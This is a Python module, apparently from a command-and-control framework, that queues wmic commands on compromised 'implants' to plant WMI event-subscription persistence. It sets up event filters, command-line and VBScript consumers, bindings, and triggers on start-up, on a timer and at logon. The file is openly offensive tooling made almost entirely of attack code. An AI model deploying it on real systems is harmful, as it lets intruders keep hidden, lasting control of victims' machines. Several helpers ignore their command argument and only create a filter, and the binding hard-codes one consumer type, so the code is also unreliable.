"""
WMI Persistence — WMI-based persistence mechanisms
"""

import time
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class WMIPersistence:
    """
    WMI persistence module
    
    Methods:
    - Event Filter
    - CommandLineEventConsumer
    - ActiveScriptEventConsumer
    - Timed events
    - Event filtering
    """
    
    @staticmethod
    def create_event_filter(implant_id: str, name: str, query: str,
                            namespace: str = "root\\cimv2") -> Optional[int]:
        """
        Create WMI Event Filter
        
        Args:
            implant_id: Beacon ID
            name: Filter name
            query: WQL query
            namespace: Namespace
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'wmic /namespace:{namespace} path __EventFilter create name="{name}", eventnamespace="{namespace}", query="{query}"'
        )
    
    @staticmethod
    def create_command_consumer(implant_id: str, name: str, command: str,
                                namespace: str = "root\\cimv2") -> Optional[int]:
        """
        Create CommandLineEventConsumer
        
        Args:
            implant_id: Beacon ID
            name: Consumer name
            command: Command to execute
            namespace: Namespace
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'wmic /namespace:{namespace} path CommandLineEventConsumer create name="{name}", CommandLineTemplate="{command}"'
        )
    
    @staticmethod
    def create_active_script_consumer(implant_id: str, name: str, script: str,
                                      namespace: str = "root\\cimv2") -> Optional[int]:
        """
        Create ActiveScriptEventConsumer
        
        Args:
            implant_id: Beacon ID
            name: Consumer name
            script: Script to execute
            namespace: Namespace
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'wmic /namespace:{namespace} path ActiveScriptEventConsumer create name="{name}", ScriptingEngine="VBScript", ScriptText="{script}"'
        )
    
    @staticmethod
    def create_binding(implant_id: str, filter_name: str, consumer_name: str,
                       namespace: str = "root\\cimv2") -> Optional[int]:
        """
        Create Filter to Consumer binding
        
        Args:
            implant_id: Beacon ID
            filter_name: Filter name
            consumer_name: Consumer name
            namespace: Namespace
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'wmic /namespace:{namespace} path __FilterToConsumerBinding create Filter=__EventFilter.Name="{filter_name}", Consumer=CommandLineEventConsumer.Name="{consumer_name}"'
        )
    
    @staticmethod
    def create_onstart_persistence(implant_id: str, name: str, command: str) -> Optional[int]:
        """
        Create persistence that runs on system start
        
        Args:
            implant_id: Beacon ID
            name: Name
            command: Command to execute
            
        Returns:
            Task ID or None
        """
        query = "SELECT * FROM __InstanceCreationEvent WITHIN 30 WHERE TargetInstance ISA 'Win32_ProcessStartTrace' AND TargetInstance.ProcessName = 'svchost.exe'"
        return manager.add_task(
            implant_id,
            f'wmic /namespace:root\\subscription path __EventFilter create name="{name}", eventnamespace="root\\cimv2", query="{query}"'
        )
    
    @staticmethod
    def create_interval_persistence(implant_id: str, name: str, command: str,
                                    interval: int = 300) -> Optional[int]:
        """
        Create persistence that runs at intervals
        
        Args:
            implant_id: Beacon ID
            name: Name
            command: Command to execute
            interval: Interval in seconds
            
        Returns:
            Task ID or None
        """
        query = f"SELECT * FROM __TimerEvent WHERE TimerId='{name}' AND Interval='PT{interval}S'"
        return manager.add_task(
            implant_id,
            f'wmic /namespace:root\\subscription path __EventFilter create name="{name}", eventnamespace="root\\cimv2", query="{query}"'
        )
    
    @staticmethod
    def create_on_logon_persistence(implant_id: str, name: str, command: str) -> Optional[int]:
        """
        Create persistence that runs on user logon
        
        Args:
            implant_id: Beacon ID
            name: Name
            command: Command to execute
            
        Returns:
            Task ID or None
        """
        query = "SELECT * FROM __InstanceCreationEvent WITHIN 30 WHERE TargetInstance ISA 'Win32_LogonSession' AND TargetInstance.LogonType = 2"
        return manager.add_task(
            implant_id,
            f'wmic /namespace:root\\subscription path __EventFilter create name="{name}", eventnamespace="root\\cimv2", query="{query}"'
        )
    
    @staticmethod
    def delete_persistence(implant_id: str, name: str, namespace: str = "root\\subscription") -> Optional[int]:
        """
        Delete WMI persistence
        
        Args:
            implant_id: Beacon ID
            name: Name
            namespace: Namespace
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'wmic /namespace:{namespace} path __EventFilter where name="{name}" delete'
        )
    
    @staticmethod
    def list_persistence(implant_id: str, namespace: str = "root\\subscription") -> Optional[int]:
        """
        List WMI persistence
        
        Args:
            implant_id: Beacon ID
            namespace: Namespace
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'wmic /namespace:{namespace} path __EventFilter list'
        )
    
    @staticmethod
    def create_all_persistence(implant_id: str, name: str, command: str) -> Dict[str, Optional[int]]:
        """
        Create all WMI persistence methods
        
        Args:
            implant_id: Beacon ID
            name: Name base
            command: Command to execute
            
        Returns:
            Dictionary of task IDs
        """
        results = {}
        results["onstart"] = WMIPersistence.create_onstart_persistence(implant_id, f"{name}_start", command)
        results["interval"] = WMIPersistence.create_interval_persistence(implant_id, f"{name}_interval", command)
        results["onlogon"] = WMIPersistence.create_on_logon_persistence(implant_id, f"{name}_logon", command)
        return results
